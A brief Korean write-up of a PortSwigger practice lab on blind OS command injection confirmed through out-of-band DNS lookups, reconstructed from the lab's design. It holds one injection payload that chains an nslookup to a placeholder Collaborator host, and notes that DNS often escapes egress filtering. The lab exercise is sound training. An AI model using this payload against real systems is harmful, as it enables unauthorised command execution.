# OOB 상호작용을 이용한 Blind OS 명령어 인젝션

- 원문: [Lab](https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

blind 상태에서 OOB(DNS) 상호작용으로 확인.

## 풀이

```
& nslookup COLLABORATOR &
```

Collaborator에 DNS 조회가 오면 실행됨.

## 포인트

- egress가 막혀도 DNS는 나가는 경우가 많다.
